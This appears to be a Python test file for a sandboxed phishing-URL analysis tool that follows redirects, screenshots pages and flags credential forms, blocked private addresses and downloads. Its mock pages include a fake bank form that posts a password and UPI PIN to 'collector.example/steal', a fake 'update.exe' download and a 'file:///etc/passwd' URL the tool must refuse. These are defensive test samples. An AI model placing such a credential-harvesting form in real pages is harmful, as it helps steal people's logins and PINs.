"""Real-browser tests. Run them inside the sandbox image:

    docker compose --profile test run --rm sandbox-tests
"""

import asyncio
import base64
import importlib.util
import os
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import pytest

from detonate import MAX_HOPS, detonate

DEMO_SITE_DIR = Path(os.environ.get(
    "DEMO_SITE_DIR", Path(__file__).resolve().parents[2] / "demo-samples" / "phishing_site"))


def serve(server):
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server.server_address[1]


@pytest.fixture(scope="module")
def demo_port():
    """Demo sample 1: the QuickShip Courier server from demo-samples/."""
    spec = importlib.util.spec_from_file_location("demo_server", DEMO_SITE_DIR / "server.py")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    server = module.make_server(port=0)
    yield serve(server)
    server.shutdown()


@pytest.fixture(scope="module")
def other_port():
    """A second local server that is NOT on the allowlist."""
    server = ThreadingHTTPServer(("127.0.0.1", 0), Pages)
    yield serve(server)
    server.shutdown()


@pytest.fixture(scope="module")
def test_port(other_port):
    Pages.other_port = other_port
    server = ThreadingHTTPServer(("127.0.0.1", 0), Pages)
    yield serve(server)
    server.shutdown()


class Pages(BaseHTTPRequestHandler):
    """Small pages for cases the demo flow doesn't cover."""

    other_port = None
    PAGES = {
        "/meta": '<meta http-equiv="refresh" content="1;url=/end"><p>Please wait</p>',
        "/end": "<h1>End</h1>",
        "/loop": "<script>setTimeout(() => location.href = '/loop?n=' + Math.random(), 300)</script>",
        "/bank": """
            <form action="https://collector.example/steal" method="post">
              <input name="user">
              <input type="password" name="pass">
              <label>UPI PIN <input type="password" name="pin"></label>
            </form>
            <input autocomplete="one-time-code" id="code">""",
    }

    def do_GET(self):
        path = self.path.split("?")[0]
        if path == "/download":
            body = b"MZ fake installer"
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Disposition", 'attachment; filename="update.exe"')
        elif path == "/to-private":
            self.send_response(302)
            self.send_header("Location", f"http://127.0.0.1:{self.other_port}/end")
            body = b""
        elif path == "/chain":  # allowed -> allowed -> private
            self.send_response(302)
            self.send_header("Location", "/to-private")
            body = b""
        elif path == "/img-to-private":  # a subresource that redirects to a private address
            body = b'<!doctype html><img src="/to-private">'
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
        elif path in self.PAGES:
            body = f"<!doctype html><html><body>{self.PAGES[path]}</body></html>".encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
        else:
            self.send_error(404)
            return
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args):
        pass


def run(url, allow, **kwargs):
    return asyncio.run(detonate(url, allow, **kwargs))


# ---- demo sample 1: QuickShip Courier ------------------------------------


@pytest.fixture(scope="module")
def quickship(demo_port):
    base = f"http://127.0.0.1:{demo_port}"
    return base, run(f"{base}/s/qs4821", [f"127.0.0.1:{demo_port}"])


def test_quickship_hops(quickship):
    base, report = quickship
    hops = report["hops"]
    assert [(h["url"], h["status"], h["arrived_by"]) for h in hops] == [
        (f"{base}/s/qs4821", 302, "initial"),
        (f"{base}/track?id=QS4821", 200, "http"),
        (f"{base}/verify?id=QS4821", 200, "js"),
    ]
    assert hops[0]["location"] == "/track?id=QS4821"
    assert report["final_url"] == f"{base}/verify?id=QS4821"
    assert report["timed_out"] is False
    assert report["error"] is None


def test_quickship_screenshots(quickship):
    _, report = quickship
    hops = report["hops"]
    assert hops[0]["screenshot"] is None  # a 302 draws nothing
    for hop in hops[1:]:
        assert base64.b64decode(hop["screenshot"])[:3] == b"\xff\xd8\xff"  # JPEG


def test_quickship_otp_and_card_form(quickship):
    base, report = quickship
    assert report["hops"][1]["forms"] == []
    assert report["hops"][2]["forms"] == [{
        "action": f"{base}/verify",
        "method": "post",
        "cross_origin": False,
        "fields": [{"name": "card", "kind": "card"}, {"name": "otp", "kind": "otp"}],
    }]


def test_quickship_blocked_without_allowlist(demo_port):
    url = f"http://127.0.0.1:{demo_port}/s/qs4821"
    report = run(url, [])
    assert report["blocked_requests"] == [{"url": url, "reason": "private_ip"}]
    assert report["hops"][0]["blocked"] == "private_ip"
    assert report["hops"][0]["status"] is None


# ---- other behaviour -------------------------------------------------------


def test_meta_refresh_is_labelled(test_port):
    report = run(f"http://127.0.0.1:{test_port}/meta", [f"127.0.0.1:{test_port}"])
    assert [h["arrived_by"] for h in report["hops"]] == ["initial", "meta"]


def test_redirect_to_unlisted_private_address_is_blocked(test_port, other_port):
    report = run(f"http://127.0.0.1:{test_port}/to-private", [f"127.0.0.1:{test_port}"])
    assert report["blocked_requests"] == [
        {"url": f"http://127.0.0.1:{other_port}/end", "reason": "private_ip"}]
    assert report["hops"][-1]["blocked"] == "private_ip"


def test_two_step_redirect_to_private_address_is_blocked(test_port, other_port):
    report = run(f"http://127.0.0.1:{test_port}/chain", [f"127.0.0.1:{test_port}"])
    assert [h["arrived_by"] for h in report["hops"]] == ["initial", "http", "http"]
    assert report["blocked_requests"] == [
        {"url": f"http://127.0.0.1:{other_port}/end", "reason": "private_ip"}]


def test_subresource_redirect_to_private_address_is_blocked(test_port, other_port):
    report = run(f"http://127.0.0.1:{test_port}/img-to-private", [f"127.0.0.1:{test_port}"])
    assert {"url": f"http://127.0.0.1:{other_port}/end", "reason": "private_ip"} in report["blocked_requests"]


def test_download_is_blocked(test_port):
    url = f"http://127.0.0.1:{test_port}/download"
    report = run(url, [f"127.0.0.1:{test_port}"])
    assert report["downloads_blocked"] == [url]


def test_password_upi_pin_and_loose_otp(test_port):
    report = run(f"http://127.0.0.1:{test_port}/bank", [f"127.0.0.1:{test_port}"])
    assert report["hops"][0]["forms"] == [
        {
            "action": "https://collector.example/steal",
            "method": "post",
            "cross_origin": True,
            "fields": [{"name": "pass", "kind": "password"}, {"name": "pin", "kind": "upi_pin"}],
        },
        {"action": None, "method": None, "cross_origin": None,
         "fields": [{"name": "code", "kind": "otp"}]},
    ]


def test_endless_redirects_hit_the_deadline(test_port):
    report = run(f"http://127.0.0.1:{test_port}/loop", [f"127.0.0.1:{test_port}"], deadline=5)
    assert report["timed_out"] is True
    assert 2 <= len(report["hops"]) <= MAX_HOPS


def test_bad_scheme_is_refused():
    with pytest.raises(ValueError):
        run("file:///etc/passwd", [])
